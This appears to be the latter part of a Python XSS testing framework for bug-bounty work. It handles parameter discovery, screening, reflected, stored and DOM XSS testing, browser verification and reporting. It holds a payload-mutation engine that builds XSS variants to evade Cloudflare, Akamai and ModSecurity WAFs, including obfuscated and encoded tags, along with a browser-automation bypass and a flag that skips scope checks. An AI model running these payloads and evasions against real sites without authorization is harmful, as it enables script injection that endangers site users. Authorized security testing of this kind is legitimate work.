    def _payload_for_sink(self, sink: str) -> str:
        for key, payload in DOM_PAYLOADS_BY_SINK.items():
            if key.lower() in sink.lower():
                return payload
        return DOM_PAYLOADS_BY_SINK["default"]

    def _dom_severity(self, sink: str) -> str:
        high_sinks = {"eval", "function", "innerhtml", "document.write"}
        return "P1" if any(s in sink.lower() for s in high_sinks) else "P2"

    def _dedupe(self, findings: list[XSSFinding]) -> list[XSSFinding]:
        seen: set[tuple[str, str]] = set()
        unique = []
        for f in findings:
            key = (f.param, f.sink)
            if key not in seen:
                seen.add(key)
                unique.append(f)
        return unique


# ---------------------------------------------------------------------------
# Phase 4: Adaptive Bypass Engine
# ---------------------------------------------------------------------------

class BypassEngine:
    """Phase 4: Adaptive payload mutation based on WAF response analysis."""

    BLOCK_SIGNATURES = {
        "blocked_tag": [
            re.compile(r"<script", re.I),
            re.compile(r"malicious", re.I),
            re.compile(r"not allowed", re.I),
        ],
        "blocked_attribute": [
            re.compile(r"onerror|onload|onclick|onfocus", re.I),
            re.compile(r"event handler", re.I),
        ],
        "blocked_quote": [
            re.compile(r"quote.*not allowed", re.I),
        ],
        "blocked_parens": [
            re.compile(r"alert\(|confirm\(|prompt\(", re.I),
        ],
        "blocked_keyword": [
            re.compile(r"alert|script|javascript", re.I),
        ],
        "waf_block": [
            re.compile(r"cloudflare|sucuri|incapsula|modsecurity|akamai", re.I),
            re.compile(r"access denied|forbidden|blocked", re.I),
            re.compile(r"reference #\d", re.I),
        ],
    }

    def detect_block_type(self, response_text: str, status_code: int) -> str:
        if _is_blocked(status_code, response_text):
            return "waf_block"
        for block_type, patterns in self.BLOCK_SIGNATURES.items():
            for pattern in patterns:
                if pattern.search(response_text):
                    return block_type
        return "NO_BLOCK"

    def adapt(self, payload: str, block_type: str) -> list[str]:
        """Return a list of bypass variants for the given block type."""
        variants: list[str] = []

        if block_type == "blocked_tag":
            variants.extend(self._alternative_tag_variants(payload))
        elif block_type == "blocked_attribute":
            variants.extend(self._alternative_attribute_variants(payload))
        elif block_type == "blocked_quote":
            variants.extend(self._no_quote_variants(payload))
        elif block_type == "blocked_parens":
            variants.extend(self._no_parens_variants(payload))
        elif block_type == "blocked_keyword":
            variants.extend(self._obfuscation_variants(payload))
        elif block_type == "waf_block":
            variants.extend(self._waf_evasion_variants(payload))

        return variants

    def _alternative_tag_variants(self, payload: str) -> list[str]:
        return [
            re.sub(r"<script[^>]*>.*?</script>", "<svg onload=alert(1)>", payload, flags=re.I | re.S),
            re.sub(r"<script[^>]*>.*?</script>", "<img src=x onerror=alert(1)>", payload, flags=re.I | re.S),
            re.sub(r"<script[^>]*>.*?</script>", "<details open ontoggle=alert(1)>", payload, flags=re.I | re.S),
            "<svg><animate onbegin=alert(1)>",
            "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
        ]

    def _alternative_attribute_variants(self, payload: str) -> list[str]:
        return [
            payload.replace("onerror=", "onload="),
            payload.replace("onerror=", "ontoggle="),
            payload.replace("onerror=", "onanimationstart="),
            payload.replace("onerror=", "onpointerenter="),
            re.sub(r"on\w+=", "onpointerover=", payload),
        ]

    def _no_quote_variants(self, payload: str) -> list[str]:
        return [
            payload.replace('"', "`").replace("'", "`"),
            payload.replace("'", "").replace('"', ""),
            re.sub(r"[\"']([^\"']+)[\"']", r"/\1/", payload),
        ]

    def _no_parens_variants(self, payload: str) -> list[str]:
        return [
            re.sub(r"alert\([^)]*\)", "alert`1`", payload),
            re.sub(r"alert\([^)]*\)", "alert`${document.domain}`", payload),
            re.sub(r"confirm\([^)]*\)", "confirm`1`", payload),
            payload.replace("alert(1)", "eval('ale'+'rt(1)')"),
            payload.replace("alert(1)", "window['alert'](1)"),
        ]

    def _obfuscation_variants(self, payload: str) -> list[str]:
        obfuscated_alert = "&#97;&#108;&#101;&#114;&#116;"
        return [
            payload.replace("alert", obfuscated_alert),
            payload.replace("alert", "\\u0061lert"),
            payload.replace("alert", "al\u200Dert"),   # Zero-width joiner
            payload.replace("script", "scr\tipt"),     # Tab in tag name
            payload.replace("<script>", "<scr\x00ipt>"),
            payload.lower().replace("script", "SCRIPT"),  # Case variation
        ]

    def _waf_evasion_variants(self, payload: str) -> list[str]:
        variants = [
            payload.replace("<", "\x3c"),
            payload.replace("<", "%3c"),
            payload + "/**/",
            "\n" + payload,
            payload.replace(" ", "\t"),
            payload.replace("=", "\x3d"),
        ]
        
        # Add advanced bypass payloads from xss_bypasses_advanced module
        if _HAS_BYPASSES:
            try:
                bypass_payloads = get_all_bypass_payloads(payload)
                # Flatten and add interesting ones
                for category, payloads in bypass_payloads.items():
                    if category in ('hpp', 'mutation_xss', 'encoding', 'waf_specific'):
                        variants.extend(payloads)
            except Exception as exc:
                print(f"  [warn] extra bypass payloads were not added: {type(exc).__name__}: {exc}")
        
        return variants


# ---------------------------------------------------------------------------
# Phase 5: Browser Verification (optional, requires Playwright)
# ---------------------------------------------------------------------------

def verify_with_browser(finding: XSSFinding) -> bool:
    """Use Playwright to confirm actual JS execution.

    False with ``finding.browser_check`` set means the browser never got to run
    the payload, which is not the same as the payload not executing.
    """
    finding.browser_check = ""
    if not _HAS_PLAYWRIGHT:
        finding.browser_check = "not run: Playwright isn't installed"
        return False

    executed = False
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
            context = browser.new_context(ignore_https_errors=True)
            page = context.new_page()
            page.add_init_script(
                "Object.defineProperty(navigator, 'webdriver', {get: () => undefined});"
            )

            dialogs: list[str] = []
            page.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))

            page.goto(finding.poc, wait_until="domcontentloaded", timeout=15000)
            page.wait_for_timeout(1500)

            executed = bool(dialogs)
            browser.close()
    except Exception as exc:
        if not executed:
            finding.browser_check = f"not measured: {type(exc).__name__}: {str(exc).splitlines()[0][:160] if str(exc) else ''}"

    return executed


# ---------------------------------------------------------------------------
# Orchestrator
# ---------------------------------------------------------------------------

class XSSFramework(_PacedPhase):
    """Integrated XSS testing pipeline orchestrator."""

    def __init__(
        self,
        target: str,
        program: str = "adhoc",
        rate_limit: float = DEFAULT_TARGET_RPS,
        payload_rate: float | None = None,
        mode: str = "full",           # "full" | "reflected" | "dom" | "stored"
        stored_urls: list[str] | None = None,
        browser_verify: bool = False,
        verbose: bool = False,
        skip_scope: bool = False,
        use_browser_bypass: bool = False,  # auto-bypass WAF via BrowserBlockFix
        attempts_path: str | Path | None = None,
        attempt_run_id: str | None = None,
    ):
        self.target = target if target.startswith(("http://", "https://")) else f"https://{target}"
        self.program = program
        # Reading the app and payload-bearing/stateful phases share the host
        # ceiling by default; pass a lower payload_rate for fragile flows.
        self.rate_limit = rate_limit
        self.payload_rate = (
            float(payload_rate) if payload_rate is not None
            else min(rate_limit, DEFAULT_PAYLOAD_RPS)
        )
        # The framework's own payload loops (adaptive bypass, browser verify)
        # pace like the phase classes: through the limiter, with 429 backoff.
        self._init_pace(self.payload_rate)
        self.mode = mode
        self.stored_urls = stored_urls or []
        self.browser_verify = browser_verify
        self.verbose = verbose
        self.skip_scope = skip_scope
        self.use_browser_bypass = use_browser_bypass
        self.attempt_run_id = attempt_run_id or new_attempt_run_id()
        self.attempts_path = Path(attempts_path) if attempts_path else self._default_attempts_path()

        if use_browser_bypass and _HAS_BROWSER_BYPASS:
            self._bbf = BrowserBlockFix(self.target, program)
            self.session = _BBFSession(self._bbf)
            print("[+] Browser bypass enabled (BrowserBlockFix): curl → stealth browser on WAF block")
        else:
            self._bbf = None
            self.session = httpx.Client(
                timeout=30,
                follow_redirects=True,
                headers={
                    "User-Agent": (
                        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) "
                        "Chrome/120.0.0.0 Safari/537.36"
                    ),
                    "Accept": "text/html,application/xhtml+xml,*/*;q=0.9",
                    "Accept-Language": "en-GB,en;q=0.9",
                },
            )

        self.discovery = ParameterDiscovery(self.session, verbose, rate_limit)
        self.screener = XSSScreener(self.session, self.payload_rate)
        self.reflected_tester = ReflectedTester(
            self.session,
            self.payload_rate,
            attempt_recorder=self._record_reflected_attempt,
        )
        self.stored_tester = StoredTester(self.session, self.payload_rate)
        self.browser_gaps: list[str] = []
        self.dom_tester = DOMTester(self.session, rate_limit)
        self.bypass_engine = BypassEngine()

        self.findings: list[XSSFinding] = []

        # Load scope if program specified
        if not skip_scope and program and program != "adhoc":
            self.scope = ScopeValidator(program)
            print(f"[+] Loaded scope for program: {program}")
        else:
            self.scope = None

        # Setup rate limiter
        self.limiter = RateLimiter(requests_per_second=5) if RateLimiter else None

    def validate_target(self, url: str) -> bool:
        """Check if URL is in scope."""
        if not self.scope:
            return True  # No scope, allow all
        return self.scope.is_in_scope(url)

    def validate_or_skip(self, url: str) -> bool:
        """Validate or log and skip."""
        if self.validate_target(url):
            return True
        print(f"    [SKIP] Out of scope: {url}")
        return False

    def run(self) -> list[XSSFinding]:
        print(f"[*] XSS Framework — Target: {self.target}")
        print(
            f"[*] Mode: {self.mode} | Read rate: {self.rate_limit}/s | "
            f"Payload rate: {self.payload_rate}/s | Program: {self.program}"
        )

        # Phase 1: Parameter discovery
        if self.mode in ("full", "reflected", "stored"):
            print("\n[Phase 1] Discovering parameters...")
            discovered_params = self.discovery.run(self.target)
            params = [p for p in discovered_params if self.validate_target(p.url)]
            if len(params) != len(discovered_params):
                print(f"[+] {len(params)} params in scope (filtered from {len(discovered_params)} total)")
            print(f"  Found {len(params)} parameters: {[p.name for p in params[:20]]}")
        else:
            params = []

        # Phase 2: Screening
        if self.mode in ("full", "reflected") and params:
            print("\n[Phase 2] Screening for reflection...")
            candidates = self.screener.screen(self.target, params)
            high = [c for c in candidates if c.priority == "HIGH"]
            med = [c for c in candidates if c.priority == "MED"]
            print(f"  HIGH priority: {len(high)}, MED: {len(med)}")
        else:
            candidates = []

        # Phase 3A: Reflected XSS
        if self.mode in ("full", "reflected"):
            print("\n[Phase 3A] Testing Reflected XSS...")
            for candidate in candidates:
                if not candidate.reflected:
                    self._record_cold_attempt(candidate)
                    continue
                self._log(f"  Testing param: {candidate.param} (ctx={candidate.context})")
                new_findings = self.reflected_tester.test(self.target, candidate)

                if not new_findings and candidate.priority == "HIGH":
                    new_findings = self._adaptive_bypass(candidate)

                if new_findings:
                    print(f"  [FOUND] {candidate.param} — {new_findings[0].payload[:60]}")
                    self.findings.extend(new_findings)

        # Phase 3B: Stored XSS
        if self.mode in ("full", "stored") and self.stored_urls:
            print("\n[Phase 3B] Testing Stored XSS...")
            for candidate in (candidates or self.screener.screen(self.target, params)):
                self._log(f"  Testing stored param: {candidate.param}")
                new_findings = self.stored_tester.test(
                    submit_url=candidate.url,
                    render_urls=self.stored_urls,
                    param=candidate.param,
                )
                if new_findings:
                    print(f"  [FOUND STORED] {candidate.param}")
                    self.findings.extend(new_findings)

        # Phase 3C: DOM XSS
        if self.mode in ("full", "dom"):
            print("\n[Phase 3C] Analyzing DOM XSS...")
            dom_findings = self.dom_tester.analyze(self.target)
            if dom_findings:
                print(f"  Found {len(dom_findings)} source-to-sink chains")
                self.findings.extend(dom_findings)

        # Phase 5: Browser verification (optional)
        if self.browser_verify and self.findings:
            print("\n[Phase 5] Browser verification...")
            for finding in self.findings:
                if not finding.confirmed:
                    finding.confirmed = verify_with_browser(finding)
                    if finding.confirmed:
                        finding.severity = "P1"
                        print(f"  [CONFIRMED] {finding.poc[:80]}")
                    elif finding.browser_check:
                        self.browser_gaps.append(f"browser:{finding.param} ({finding.browser_check})")

        self.findings = self._dedupe(self.findings)
        self._save_report()
        self._print_summary()

        return self.findings

    def _default_attempts_path(self) -> Path:
        """Use XSS's lane-owned generic run stream; test details stay in metadata."""
        return resolve_attempts_path(
            self.program,
            lane="xss",
            run_id=self.attempt_run_id,
        )

    def _record_reflected_attempt(self, probe: dict[str, Any]) -> None:
        """Persist one payload comparison while preserving the Core envelope."""
        append_attempt(
            self.attempts_path,
            {
                "timestamp": utc_timestamp(),
                "tool": "xss_framework",
                "run_id": self.attempt_run_id,
                **probe,
            },
        )

    def _record_cold_attempt(self, candidate: ScreenResult) -> None:
        append_attempt(
            self.attempts_path,
            {
                "timestamp": utc_timestamp(),
                "tool": "xss_framework",
                "run_id": self.attempt_run_id,
                "target": candidate.url,
                "outcome": "cold",
                "stop_reason": "raw_response_only_inconclusive",
                "param": candidate.param,
                "context": candidate.context,
                "raw_response_evidence": "marker_absent",
                "recommended_follow_up": "browser_rendered_reflection_or_stored_xss",
            },
        )

    def _adaptive_bypass(self, candidate: ScreenResult) -> list[XSSFinding]:
        """Try adaptive bypass for high-priority candidates."""
        findings: list[XSSFinding] = []

        for base_payload in REFLECTED_PAYLOADS["standard"]:
            url = _inject_param(candidate.url, candidate.param, base_payload)
            self._pace(url)
            try:
                resp = self.session.get(url, timeout=12)
                self._observe(resp)
            except Exception as exc:
                self._record_bypass_probe(candidate, base_payload, url, "adaptive_baseline", error=str(exc))
                continue

            self._record_bypass_probe(candidate, base_payload, url, "adaptive_baseline", response=resp)
            block_type = self.bypass_engine.detect_block_type(resp.text, resp.status_code)
            if block_type == "NO_BLOCK":
                continue

            self._log(f"    WAF block type: {block_type}, trying bypass variants...")
            variants = self.bypass_engine.adapt(base_payload, block_type)

            for variant in variants:
                url = _inject_param(candidate.url, candidate.param, variant)
                self._pace(url)
                try:
                    resp = self.session.get(url, timeout=12)
                    self._observe(resp)
                except Exception as exc:
                    self._record_bypass_probe(candidate, variant, url, f"bypass:{block_type}", error=str(exc))
                    continue

                self._record_bypass_probe(candidate, variant, url, f"bypass:{block_type}", response=resp)
                body = resp.text
                if variant in body and not _is_blocked(resp.status_code, body) and not _only_in_inert_contexts(body, variant):
                    findings.append(XSSFinding(
                        type="reflected",
                        url=url,
                        param=candidate.param,
                        payload=variant,
                        context=candidate.context,
                        sink="reflection",
                        poc=url,
                        severity="P2",
                        bypass_tier=f"bypass:{block_type}",
                        evidence=_snippet(body, variant),
                    ))
                    return findings

        return findings

    def _record_bypass_probe(
        self,
        candidate: ScreenResult,
        payload: str,
        url: str,
        payload_family: str,
        *,
        response: Any | None = None,
        error: str | None = None,
    ) -> None:
        if error is not None:
            outcome, stop_reason, status = "request_error", "request_failed", None
        else:
            assert response is not None
            body = response.text
            status = response.status_code
            if _is_blocked(status, body):
                outcome, stop_reason = "blocked", "response_blocked"
            elif payload in body:
                outcome, stop_reason = "reflected_intact", "payload_reflected_intact"
            else:
                outcome, stop_reason = "not_reflected", "payload_did_not_reflect_intact"
        self._record_reflected_attempt(
            {
                "event_type": "probe",
                "vuln_class": "xss",
                "target": url,
                "outcome": outcome,
                "stop_reason": stop_reason,
                "payload": payload,
                "payload_family": payload_family,
                "param": candidate.param,
                "context": candidate.context,
                "http_status": status,
                "error": error,
            }
        )

    def _dedupe(self, findings: list[XSSFinding]) -> list[XSSFinding]:
        seen: set[tuple[str, str, str, str]] = set()
        unique = []
        for f in findings:
            key = (f.url, f.param, f.payload, f.type)
            if key not in seen:
                seen.add(key)
                unique.append(f)
        return unique

    def partial_sources(self) -> list[str]:
        return [source for phase in (self.discovery, self.screener, getattr(self, "reflected_tester", None),
                                                               self.stored_tester, self.dom_tester)
                for source in getattr(phase, "partial_sources", [])] + getattr(self, "browser_gaps", [])

    def status(self) -> str:
        """Say `not measured` when the app never answered: zero findings then mean nothing."""
        if not any(getattr(phase, "answered", 0) for phase in (self.discovery, self.screener, self.dom_tester)):
            return "not measured"
        return "incomplete" if self.partial_sources() else "complete"

    def _save_report(self) -> None:
        ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
        out_dir = (
            Path.home()
            / "Shared"
            / "bounty_recon"
            / self.program
            / "agent_shared"
            / "findings"
            / "xss"
            / "framework"
        )
        out_dir.mkdir(parents=True, exist_ok=True)

        # JSON
        report = {
            "target": self.target,
            "program": self.program,
            "mode": self.mode,
            "timestamp": ts,
            "total_findings": len(self.findings),
            "confirmed_count": sum(1 for f in self.findings if f.confirmed),
            # Sources that answered incompletely. Empty means every source this
            # run consulted answered in full; a later reader must be able to
            # tell "nothing there" from "we could not see all of it".
            "status": self.status(),
            "partial_sources": self.partial_sources(),
            "findings": [asdict(f) for f in self.findings],
        }
        json_path = out_dir / f"xss_framework_{ts}.json"
        json_path.write_text(json.dumps(report, indent=2), encoding="utf-8")

        # Markdown
        lines = [
            f"# XSS Framework — {self.target}",
            f"",
            f"- **Program**: {self.program}",
            f"- **Mode**: {self.mode}",
            f"- **Status**: {self.status()}",
            f"- **Timestamp**: {ts}",
            f"- **Findings**: {len(self.findings)} ({sum(1 for f in self.findings if f.confirmed)} confirmed)",
            f"",
        ]
        for f in self.findings:
            confirmed_tag = " ✓ CONFIRMED" if f.confirmed else ""
            lines += [
                f"## [{f.severity}] {f.type.upper()}{confirmed_tag} — `{f.param}`",
                f"- **Type**: {f.type}",
                f"- **Context**: {f.context}",
                f"- **Sink**: {f.sink}",
                f"- **Bypass Tier**: {f.bypass_tier}",
                f"- **Payload**: `{f.payload}`",
                f"- **PoC**: `{f.poc}`",
                f"- **Evidence**: `{f.evidence[:200]}`",
                f"",
            ]

        md_path = out_dir / f"xss_framework_{ts}.md"
        md_path.write_text("\n".join(lines), encoding="utf-8")
        print(f"\n[+] Report saved: {json_path}")

    def _print_summary(self) -> None:
        print("\n" + "=" * 60)
        print("  XSS FRAMEWORK RESULTS")
        print("=" * 60)
        print(f"  Target  : {self.target}")
        print(f"  Status  : {self.status().upper()}")
        for source in self.partial_sources():
            print(f"            not read: {source}")
        print(f"  Total   : {len(self.findings)}")
        print(f"  P1      : {sum(1 for f in self.findings if f.severity == 'P1')}")
        print(f"  P2      : {sum(1 for f in self.findings if f.severity == 'P2')}")
        print(f"  Confirmed (browser): {sum(1 for f in self.findings if f.confirmed)}")
        print("=" * 60)
        for f in self.findings:
            tag = "[CONFIRMED]" if f.confirmed else f"[{f.severity}]"
            print(f"  {tag} {f.type:10s} {f.param:20s} {f.payload[:50]}")

    def _get(self, url: str, **kwargs):
        """GET using browser-bypass session if enabled, else plain httpx."""
        return self.session.get(url, **kwargs)

    def _post(self, url: str, **kwargs):
        """POST using browser-bypass session if enabled, else plain httpx."""
        return self.session.post(url, **kwargs)

    def _log(self, msg: str) -> None:
        if self.verbose:
            print(msg)

    def close(self) -> None:
        self.session.close()


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

WAF_BLOCK_CODES = {403, 406, 429, 503}
# Text only a block page carries. A vendor name or the word "blocked" is not
# enough: plenty of normal pages load a script from cloudflare.com.
WAF_BLOCK_PAGE = re.compile(
    r"<title>\s*(?:access denied|request rejected|attention required!|just a moment|sucuri website firewall)"
    r"|sorry, you have been blocked|the requested url was rejected|incapsula incident id"
    r"|errors\.edgesuite\.net|generated by (?:mod_security|wordfence)",
    re.I,
)


def _is_blocked(status_code: int, body: str) -> bool:
    return status_code in WAF_BLOCK_CODES or bool(WAF_BLOCK_PAGE.search(body))


def _fetch_problem(exc: Exception) -> str:
    response = getattr(exc, "response", None)
    return f"HTTP {response.status_code}" if response is not None else str(exc) or type(exc).__name__


def _inject_param(base_url: str, param: str, value: str) -> str:
    parsed = urlparse(base_url)
    existing = parse_qs(parsed.query, keep_blank_values=True)
    existing[param] = [value]
    new_query = urlencode({k: v[0] for k, v in existing.items()})
    return parsed._replace(query=new_query).geturl()


def _strip_query(url: str) -> str:
    split = urlsplit(url)
    return urlunsplit((split.scheme, split.netloc, split.path, "", ""))


def _snippet(body: str, marker: str, radius: int = 100) -> str:
    idx = body.find(marker)
    if idx == -1:
        idx = html.unescape(body).find(marker)
    if idx == -1:
        return body[:200].replace("\n", " ")
    start = max(0, idx - radius)
    end = min(len(body), idx + len(marker) + radius)
    return body[start:end].replace("\n", " ").strip()


def _html_comment_spans(body: str) -> list[tuple[int, int]]:
    line_starts = [0]
    for match in re.finditer("\n", body):
        line_starts.append(match.end())

    class CommentSpans(HTMLParser):
        def __init__(self):
            super().__init__(convert_charrefs=False)
            self.spans: list[tuple[int, int]] = []

        def handle_comment(self, data: str) -> None:
            line, column = self.getpos()
            start = line_starts[line - 1] + column
            self.spans.append((start, start + len(data) + len("<!--") + len("-->")))

    parser = CommentSpans()
    parser.feed(body)
    return parser.spans


def _only_in_html_comments(body: str, payload: str) -> bool:
    """True only when every intact echo sits wholly inside an HTML comment."""
    spans = _html_comment_spans(body)
    return all(
        any(start <= match.start() and match.end() <= end for start, end in spans)
        for match in re.finditer(re.escape(payload), body)
    )


def _only_in_inert_contexts(body: str, payload: str) -> bool:
    """True only when every intact echo is comment text or quoted JS data."""
    spans = _html_comment_spans(body)
    for match in re.finditer(re.escape(payload), body):
        if any(start <= match.start() and match.end() <= end for start, end in spans):
            continue
        # Only classify a clearly open single/double-quoted script literal.
        opens = list(re.finditer(r"<script\b[^>]*>", body[:match.start()], re.IGNORECASE))
        if not opens:
            return False
        start = opens[-1].end()
        close = re.search(r"</script\s*>", body[start:], re.IGNORECASE)
        close_at = start + close.start() if close else len(body)
        if close_at < match.start():
            return False

        from agents.js_literal_context import literal_at
        quote = literal_at(body[start:match.start()], match.start() - start)
        if quote not in ("'", '"'):
            return False

        # A script close inside the payload may activate later markup. Do not
        # suppress it unless the rest of the payload has no further opening tag.
        if close is not None and close_at < match.end() and "<" in body[close_at + len(close.group()):match.end()]:
            return False
        escaped = False
        for char in body[match.start():min(close_at, match.end())]:
            if escaped:
                escaped = False
            elif char == "\\":
                escaped = True
            elif char == quote:
                return False
    return True


def _empty_result(url: str, error: str = "") -> dict:
    return {
        "url": url,
        "blocked": False,
        "reflected_intact": False,
        "inert_echo": False,
        "executed": False,
        "evidence": error,
        "status": 0,
    }


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main() -> int:
    parser = argparse.ArgumentParser(
        description="XSS Framework — Integrated multi-phase XSS testing pipeline.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Modes:
  full       All phases: discovery → screen → reflected + stored + DOM
  reflected  Parameter discovery → screen → reflected XSS only
  dom        DOM source-to-sink analysis only
  stored     Parameter discovery → screen → stored XSS (requires --stored-url)
  discover   Parameter discovery only (print found params, no testing)
  screen     Discovery + reflection screening only

Examples:
  python3 xss_framework.py --target "https://target.com/search?q=test" --program myprog
  python3 xss_framework.py --target "https://target.com" --mode dom
  python3 xss_framework.py --target "https://target.com/post" --mode stored \\
      --stored-url "https://target.com/forum/thread/1" --program myprog
  python3 xss_framework.py --target "https://target.com" --mode full \\
      --browser-verify --rate-limit 1 --verbose
        """,
    )
    parser.add_argument("--target", required=True, help="Target URL")
    parser.add_argument("--program", default="adhoc", help="Bug bounty program name")
    parser.add_argument(
        "--mode",
        choices=["full", "reflected", "dom", "stored", "discover", "screen"],
        default="full",
        help="Testing mode (default: full)",
    )
    parser.add_argument(
        "--stored-url",
        dest="stored_urls",
        nargs="+",
        metavar="URL",
        help="URLs where stored XSS would render (for stored mode)",
    )
    parser.add_argument(
        "--rate-limit",
        "--rate",
        dest="rate_limit",
        type=float,
        default=DEFAULT_TARGET_RPS,
        help=f"Requests per second for reading the app (default: {DEFAULT_TARGET_RPS}; use the program's limit when it publishes a lower one)",
    )
    parser.add_argument(
        "--payload-rate",
        dest="payload_rate",
        type=float,
        default=None,
        help=(
            "Requests per second for payload-bearing and stored phases "
            f"(default: min(--rate-limit, {DEFAULT_PAYLOAD_RPS}); pass a lower rate for "
            "authenticated, state-changing, or fragile flows)"
        ),
    )
    parser.add_argument("--browser-verify", action="store_true", help="Browser-verify findings with Playwright")
    parser.add_argument(
        "--browser-bypass",
        action="store_true",
        help="Use browser automation when WAF blocks (auto-bypass Akamai, Cloudflare, etc.)",
    )
    parser.add_argument("--output", help="Output JSON file path")
    parser.add_argument("--verbose", "-v", action="store_true", help="Verbose output")
    parser.add_argument("--skip-scope", action="store_true", help="Skip scope validation")

    args = parser.parse_args()

    framework = XSSFramework(
        target=args.target,
        program=args.program,
        rate_limit=args.rate_limit,
        payload_rate=args.payload_rate,
        mode=args.mode,
        stored_urls=args.stored_urls or [],
        browser_verify=args.browser_verify,
        verbose=args.verbose,
        skip_scope=args.skip_scope,
        use_browser_bypass=args.browser_bypass,
    )

    try:
        # Handle info-only modes
        if args.mode == "discover":
            params = framework.discovery.run(framework.target)
            print(f"[+] Discovered {len(params)} parameters:")
            for p in params:
                print(f"  [{p.source:8s}] {p.name} (priority={p.priority})")
            framework.close()
            return 0

        if args.mode == "screen":
            params = framework.discovery.run(framework.target)
            candidates = framework.screener.screen(framework.target, params)
            print(f"\n[+] Screen results ({len(candidates)} reflective params):")
            for c in candidates:
                print(f"  [{c.priority}] {c.param} ctx={c.context} near_sink={c.near_sink}")
            framework.close()
            return 0

        findings = framework.run()

        if args.output:
            data = [asdict(f) for f in findings]
            Path(args.output).write_text(json.dumps(data, indent=2), encoding="utf-8")
            print(f"[+] Results saved: {args.output}")

        if not findings and framework.status() == "not measured":
            return 2
        if not findings and framework.status() == "incomplete":
            print(f"INCOMPLETE: {len(framework.partial_sources())} parts got no answer", file=sys.stderr)
            return 3
        return 0 if findings else 1

    except KeyboardInterrupt:
        print("\n[!] Interrupted.")
        return 130
    finally:
        framework.close()


if __name__ == "__main__":
    sys.exit(main())
